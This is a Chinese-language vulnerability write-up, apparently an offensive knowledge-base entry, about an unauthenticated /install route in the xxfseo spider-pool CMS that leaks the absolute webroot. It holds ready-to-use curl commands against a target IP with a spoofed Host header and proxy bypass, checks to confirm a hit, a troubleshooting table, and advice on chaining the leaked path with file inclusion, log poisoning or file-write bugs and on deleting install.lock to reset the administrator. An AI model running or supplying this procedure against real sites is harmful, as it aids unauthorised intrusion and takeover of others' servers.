# xxfseo 站群 CMS /install 未授权回显安装锁路径与绝对 webroot

## 前置条件
- 目标为 xxfseo 系「蜘蛛池/泛目录」站群 CMS（PHP；webroot 下存在 `temp/install.lock`）。
- 能直连源站 `IP:443`，`Host` 与 SNI 用该站**品牌域**；本机若有代理/代理池必须 `--noproxy '*'`。
- 零凭据：无需 Cookie / Token / 账号。

## 复现

```bash
TARGET_IP=<源站IP>
BRAND_HOST=<该站品牌域名>

curl -sk --noproxy '*' --http1.1 \
     -H "Host: $BRAND_HOST" \
     -D - "https://$TARGET_IP/install"
```

变体（同结果）：

```bash
curl -sk --noproxy '*' --http1.1 -H "Host: $BRAND_HOST" \
     "https://$TARGET_IP/install?x=1"
```

## 判据

1. `HTTP/1.1 200 OK`，`Content-Type: text/html; charset=utf-8`，正文极短（实测 **103 字节**）。
2. 正文为（原样）：

```text
安装程序已锁定，如需重新安装，请删除此文件：/www/wwwroot/<项目目录>/temp/install.lock
```

其中 `<项目目录>` 是真实部署目录名（实测回显为该站的拼音项目名，即绝对 webroot
`/www/wwwroot/<项目目录>/`）。

3. **阴性对照（必做，区分真路由与 catch-all）**：

```bash
# 不存在的路由 / 目录形态 → 回落 200，约 78–83KB 的「HTML SiteMap」蜘蛛页
curl -sk --noproxy '*' --http1.1 -H "Host: $BRAND_HOST" \
     -o /dev/null -w '%{http_code} %{size_download}\n' "https://$TARGET_IP/install/"
curl -sk --noproxy '*' --http1.1 -H "Host: $BRAND_HOST" \
     -o /dev/null -w '%{http_code} %{size_download}\n' "https://$TARGET_IP/install.php"
```

两条都应是 `200` + 约 80KB，而 `/install` 是 `200` + 约 100 字节，说明 `/install` 是真实路由。

## 泄露内容与利用方向

- **绝对 webroot**：`/www/wwwroot/<项目目录>/`（宝塔默认布局）。可直接用于：
  - 与任何 LFI / 文件包含 / 模板路径参数拼接；
  - 日志投毒、session 文件、`temp/` 缓存文件的绝对路径定位；
  - 任意文件写入/删除类漏洞的落地路径构造。
- **安装锁位置**：`temp/install.lock`。存在即表示安装已完成；若后续获得删除/写入能力，
  删除锁文件可重新走安装流程，尝试重置管理员。
- 同族交叉印证：同一套 CMS 的 `/static/admin/*.html` 后台模板源码与 `/temp/repass.lock`
  也可未授权读（KB id=899），与本条一起可完整还原该程序的后台与目录结构。

## 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 200 + 约 80KB「HTML SiteMap」随机链接页 | catch-all 兜底，`/install` 路由已不存在，别误判为命中 |
| 403 / 404 | `install` 目录被 deny 或安装程序已清理 |
| 拿到代理页、假 200 | 未加 `--noproxy '*'`，本机代理拦截 |
| 返回默认站 / 宝塔默认页 | `Host`/SNI 不是该站品牌域；多 A 记录时用 `--resolve` 钉源站 |
| 同一 IP 多站互相串 | 站群共用 IP，必须用目标站品牌域做 Host，不能直接用 IP 访问 |

## 影响与定级

- low：仅泄露绝对路径与安装状态，不直接提供读写。
- 但作为「路径原语」价值高：站群/百度蜘蛛池这类程序后续若出现任意文件读/写、模板注入、
  日志包含等漏洞，本条给出的绝对前缀可直接闭环。